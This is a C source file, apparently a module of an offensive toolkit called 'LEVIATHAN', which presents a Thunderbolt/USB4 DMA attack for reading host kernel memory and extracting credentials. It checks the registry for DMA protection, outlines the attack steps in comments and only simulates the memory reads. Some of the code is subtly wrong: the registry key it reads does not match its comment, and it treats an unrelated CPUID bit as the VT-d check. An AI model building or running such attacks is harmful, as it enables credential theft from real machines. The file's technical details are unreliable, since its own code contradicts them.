/*
 * LEVIATHAN — THUNDERBOLT/USB4 DMA ATTACK
 *
 * Exploits Thunderbolt/USB4 DMA to read/write host physical memory
 * directly from a malicious peripheral, bypassing IOMMU if
 * DMA Remapping is disabled or misconfigured.
 *
 * Math:
 *   Thunderbolt descriptor: address = (page << 12) | offset
 *   DMA transfer: descriptor.addr = target_phys, descriptor.size = count
 *   IOMMU bypass: if IOMMU identity-mapped or disabled → full access
 */

#include "../include/advanced.h"

void ad_thunderbolt_dma(void) {
    /* Check if DMA Remapping (IOMMU) is enabled */
    /* Registry: HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard\Scenarios\HypervisorEnforcedCodeIntegrity
     * If 0 or absent → DMA protection disabled */

    HKEY hKey = NULL;
    int dma_protection = 0;

    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\DMA",
        0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        DWORD size = sizeof(val);
        if (RegQueryValueExA(hKey, "Enabled", NULL, NULL,
                            (BYTE*)&val, &size) == ERROR_SUCCESS) {
            dma_protection = val;
        }
        RegCloseKey(hKey);
    }

    if (!dma_protection) {
        /* DMA protection disabled — Thunderbolt DMA works unimpeded */

        /* In a real attack, a Thunderbolt device would:
         * 1. Enumerate available PCIe devices via TBT config space
         * 2. Claim a BAR window for DMA
         * 3. Read physical memory by writing target_phys to DMA engine
         * 4. Extract credentials from kernel memory
         *
         * The DMA descriptor math:
         *   struct dma_desc {
         *     u64 addr;   // target physical address
         *     u32 size;   // transfer size in bytes
         *     u32 flags;  // direction, interrupt, etc.
         *   };
         *
         * To read kernel memory:
         *   desc.addr = cr3_value_leaked_from_side_channel
         *   desc.size = 4096
         *   desc.flags = DMA_DIR_READ
         *
         * The DMA engine reads 4KB from the target physical address
         * into the Thunderbolt device's local memory, which the
         * attacker reads via the TBT config space.
         */

        /* Simulated DMA read targets (physical addresses to probe) */
        u64 dma_targets[] = {
            0x1000,      /* BIOS region */
            0x100000,    /* 1MB — kernel boot region */
            0x10000,     /* IVT/BDA */
            0xA0000,     /* VGA memory */
            0xF0000,     /* BIOS ROM */
        };

        for (int i = 0; i < 5; i++) {
            /* In a real attack: set DMA descriptor addr = dma_targets[i] */
            (void)dma_targets[i];
        }

        g_state.mod_count++;
    }

    /* Also check for VT-d (Intel IOMMU) presence */
    int cpuinfo[4];
    __cpuid(cpuinfo, 1);
    if (cpuinfo[2] & (1 << 23)) {
        /* VT-d present — DMA remapping may be active */
        /* Bypass: some systems have identity-mapped domains
         * (no isolation) which effectively disable IOMMU protection */
    }
}
